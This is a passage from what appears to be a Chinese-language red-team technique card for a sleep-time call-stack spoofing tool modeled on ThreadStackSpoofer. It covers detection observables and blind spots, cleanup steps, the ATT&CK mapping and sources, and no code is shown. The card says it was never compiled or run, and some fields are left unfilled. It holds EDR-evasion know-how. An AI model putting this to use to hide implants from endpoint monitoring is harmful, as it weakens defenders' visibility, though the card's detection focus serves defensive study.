- **直接调用 `NtDelayExecution` 与线程等待状态**：被 hook 的 `Sleep` 不在系统 DLL 内执行原实现，而是由 `HookedSleep` 直接调用未挂钩的 `ntdll!NtDelayExecution(FALSE, &negativeInterval)`，因此 `NtDelayExecution` 之上看不到正常的 `kernelbase!Sleep` 帧；等待期间线程状态为 `DelayExecution`，唤醒后 `RtlRestoreContext` 恢复寄存器回到调用者，窗口结束栈恢复。ETW-TI（若开启并带栈）可看到 `NtDelayExecution` 由自有模块 `HookedSleep` 发起而非 `kernelbase!Sleep`，与同进程其它正常 `Sleep` 调用形成对照；`Microsoft-Windows-Kernel-Process` 可关联 `runFormal` 在 hook 安装后创建的短生命周期工作线程及其退出。判据是同一线程在 `NtDelayExecution` 时的调用者模块与预期 `kernelbase` 不符、且线程创建/启动记录与栈上线程启动帧不匹配。盲区：仅采样线程状态或仅看 `NtDelayExecution` 事件无法区分本卡与合法直接调用；ETW-TI 未部署时此路径无 Sysmon 事件可替代。
- **自产日志仅作为靶场对照，不是外部检测证据**：`hook.resolve`、`fake.target`、`hook.installed`、`spoof.begin`、`sleep.return`、`slots.restored`、`spoof.ok`、`hook.removed` 与 `spoof.reject`/`spoof.fail`/`restore.fail` 是程序自己写到 `stderr` 的 JSON Lines，可用于和外部采集的栈样本、页快照按时间与 PID/TID 对齐，但不代表 EDR 或 ETW 已产生对应事件。所有日志只含模块短名、RVA、槽数量、耗时与短码，不含绝对地址、栈内容、配置原文或密钥；`--selftest` 与 `--help` 不创建线程、不安装 hook、不写栈，不能用来验证睡眠窗口检测是否生效。
- **CET 与失败画像**：正式模式遇到 `UserShadowStack` 生效时在安装前以 `E_VERIFY` 退出，因此本卡不主动触发 `#CP`；若在未启用、但由外部策略/调试器强制影子栈或破坏恢复顺序的环境中运行，恢复后 `ret` 使用被改写过的普通栈返回地址会与影子栈副本不一致，表现为进程异常终止（Windows Application Error 1000 / WER 1001 可作为辅助锚点，具体异常码与事件字段**写卡时回填**），或在 `restoreReturnSlots` 失败时由 `restore.fail` 后自终止。`/O2` 缺帧指针、只读栈页或伪帧校验失败则走 `spoof.reject` 并在写槽前退出 3，栈内容不应出现伪造帧。
- **ATT&CK 回填**：`T1562.006`（Impair Defenses: Indicator Blocking，<https://attack.mitre.org/techniques/T1562/006/>；睡眠窗口内清零或替换返回地址，使基于栈回溯的指示被截断或误导）与父技术 `T1562`（Impair Defenses，<https://attack.mitre.org/techniques/T1562/>；Defense Evasion/TA0005）；本卡不改写安全产品、不关闭 ETW/AMSI、不写持久化，仅按对栈类遥测可见性的影响归类。库内该卡专属检测规则映射条目与具体规则名**写卡时回填**；检测映射见 [调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md) 与 [睡眠混淆与内存加密：检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)。

## 清理与回滚

- 程序内正常清理：`RtlRestoreContext` 返回调用者后，`runFormal` 回收工作线程句柄并调用 `removeSleepHook` 逐字节还原 `Sleep` 入口原始 13 字节与页保护；`ResourceGuard` 析构负责关闭完成事件、线程句柄并在异常路径尽力卸载 hook（失败记 `cleanup.warn`）；正常与失败路径在退出前调用 `clearSealedBuffer` 并 `SecureZeroMemory` 清除运行时密钥种子与加密封槽。`HookedSleep` 校验失败发生在写槽之前，清空半形成的密封记录后等待并正常返回；恢复标签失败无法安全返回时已主动 `TerminateProcess(GetCurrentProcess(), 3)`。
- 异常回滚：若进程因 `restore.fail`、外部终止或调试器介入而异常结束，不再信任该进程内栈与 hook 状态；关闭自有测试进程，必要时恢复隔离测试虚拟机在运行前的快照。本卡不修改系统 DLL 磁盘文件、不写注册表/计划任务/服务、不跨进程注入、不创建网络连接，因此无需清理系统级持久化；若与其它实验共用靶场，先确认没有残留 `spoofsleep.exe` 进程或已加载的系统 DLL 内存补丁（重启或恢复快照即可消除）。
- 复验方法：在未启用 CET 影子栈的隔离 Windows 10/11 x64 靶场以 `/Od /Oy-` 构建后先运行 `spoofsleep.exe --selftest`，确认输出 `selftest.ok` 且不产生工作线程；正式运行后检查 `stderr` 末尾出现 `spoof.ok` 或对应 `fatal`/`spoof.fail`，按 PID/TID 与外部栈采样、页快照和 ETW-TI 记录对齐时间窗口；确认进程退出后系统 DLL 页面恢复原样。`--sleep-ms` 取 5000–15000 便于外部工具在窗口内采样，测试后恢复默认或删除配置。
- 删除测试产物：删除编译生成的 `spoofsleep.exe`、`.obj`、`.pdb`（若有）、临时 `cskf.json`、重定向的 `stderr` 日志与任何自建 ETW/Sysmon 采集副本；核对提交范围内只保留本卡 Markdown 与库内既有资料，无二进制、日志、配置或转储残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_SLEEP_MS`、`CSKF_SPOOF_DEPTH`、`CSKF_FAKE_RET_ADDR`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_SLEEP_MS CSKF_SPOOF_DEPTH CSKF_FAKE_RET_ADDR`）；若为对照观测临时启用 ETW-TI/Analytic 会话或 Sysmon `calltrace` 选项，用备份配置恢复并停止自建会话；复验 `Get-ChildItem Env:CSKF_*` 为空且采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元、构建/校验与收尾四节、写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-215 需求行与交付约定）。
- [控制通道与远程任务代码卡 README](../README.md)：本目录与检查任务归属；本次交付按限制只写卡文件，未更新 README 与交接表。
- 检测对照：[调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md)（第 1–4 节：观测层次、栈页扫描、StackWalk 复算与盲区）、[睡眠混淆与内存加密：检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)（第 1–5 节：ETW-TI `NtDelayExecution`/`NtProtectVirtualMemory`、页快照与盲区）、[调用栈欺骗：机制与源码拆解](../../../../检测响应/终端检测机制深挖/调用栈欺骗/机制与源码拆解.md)（x64 `.pdata`/`RtlVirtualUnwind` 回溯与伪帧约束）。
- 上游归档与来源说明：[来源说明：开源红队工具手册](../../../../参考资料/来源说明/红队与对抗/开源红队工具手册.md) 的 ThreadStackSpoofer 条目（固定提交、归档文件、许可）、[ThreadStackSpoofer README.md](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/README.md)（`MySleep` 截断栈展开的原理、适用范围与局限）、[main.cpp](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/ThreadStackSpoofer/main.cpp)（`MySleep`、`_AddressOfReturnAddress`、保存/清零/恢复返回地址槽）、[header.h](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/ThreadStackSpoofer/header.h)、[LICENSE.txt](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/LICENSE.txt)（MIT）；本卡为独立实现的单文件程序，只参照机制与接口约定，未复制上游源码。
- 同主题扩展阅读：[调用栈伪造](../../../../检测响应/免杀与终端规避/代码卡/规避/spoof/调用栈伪造.md)（`.pdata` 帧槽校验与检测观测写法）、[挂起线程栈帧伪造](挂起线程栈帧伪造.md)（帧指针链、CET 拒绝与收尾格式）、[免杀与EDR对抗的公开研究材料](../../../../参考资料/引用原文/开源红队工具手册/免杀与EDR对抗的公开研究材料.md) 第 5 节（ThreadStackSpoofer 原文摘录与实验清理清单）。

### 官方文档与标准（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（VS 2022 x64 工具集；按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| RtlCaptureContext / RtlRestoreContext / RtlLookupFunctionEntry / RtlVirtualUnwind / GetCurrentThreadStackLimits | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlcapturecontext> ；<https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlrestorecontext> ；<https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtllookupfunctionentry> ；<https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlvirtualunwind> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-getcurrentthreadstacklimits> | Windows SDK 10.0.22621 对应文档；`CONTEXT`/展开函数语义以目标 SDK 头文件为准 | 文档 CC BY 4.0 |
| GetProcessMitigationPolicy / VirtualProtect / VirtualQuery / CreateThread / CreateEventW | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-getprocessmitigationpolicy> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualquery> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> ；<https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-createeventw> | `ProcessUserShadowStackPolicy`=18、`UserShadowStack` 为 `Flags` 位 0（SDK 10.0.22621 枚举值，以编译头为准） | 文档 CC BY 4.0 |
| x64 Exception Handling / PE Format（`.pdata`、`RUNTIME_FUNCTION`、`UNWIND_INFO`） | Microsoft | <https://learn.microsoft.com/en-us/cpp/build/exception-handling-x64> ；<https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | x64 展开表与 unwind opcode 语义；以目标 Windows SDK 头文件为准 | 文档 CC BY 4.0 |
| `NtDelayExecution`（`ntdll.dll` 原生导出） | Microsoft（Windows SDK / `ntdll.lib` 与系统 `ntdll.dll`） | 非 Win32 公开文档 API；本卡经 `GetProcAddress(ntdll, "NtDelayExecution")` 解析，负 `LARGE_INTEGER` 为相对 100 ns 间隔、`Alertable=FALSE` 的语义按库内睡眠混淆检测映射与调用栈机制对照使用 | 随 Windows 10/11 x64 版本变化；以目标系统 `ntdll.dll` 为准 | 系统组件使用受 Microsoft 软件许可约束；本卡仅调用公开导出并作机制说明 |
| ThreadStackSpoofer（上游工具） | mgeeky | <https://github.com/mgeeky/ThreadStackSpoofer> | 固定提交 `f67caea38a7acdb526eae3aac7c451a08edef6a9`（库内归档取得日期 2026-12-23） | MIT（仅机制对照与库内相对链接引用；本卡源码独立实现） |
| MITRE ATT&CK：T1562.006 Impair Defenses: Indicator Blocking；T1562 Impair Defenses | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/006/> ；<https://attack.mitre.org/techniques/T1562/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可与证据状态

本文与所附 C++17 单文件源码为项目原创内容，采用 MIT 许可（项目补写）。上游 ThreadStackSpoofer 为 MIT 许可，本卡仅通过库内相对链接引用其 README、`main.cpp` 与 `header.h` 作机制对照，未复制其源码，不构成再授权；文中引用的 Microsoft 产品名称、API 名称、结构体与字段名、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。文中不包含真实 C2 地址、公网地址、令牌、凭据、密钥、真实绝对返回点或恶意载荷；示例时间戳、PID、RVA、槽数量、耗时与日志均为虚构或运行时派生，`<FAKE_RET_ADDR>` 示例不写死任何绝对地址。

**证据状态：`文档核对`**。全部内容依据库内规范、上游归档与本卡源码静态核对，**未在 Windows 上编译、未实际运行、未采集任何 ETW/Sysmon/内存扫描事件**；`--selftest` 输出、日志事件与检测规则方向为设计与文档推理，落地前需在隔离靶场按目标 Windows/Sysmon 版本验证，规则名与阈值按交接流程回填。
取得日期：2026-12-23。




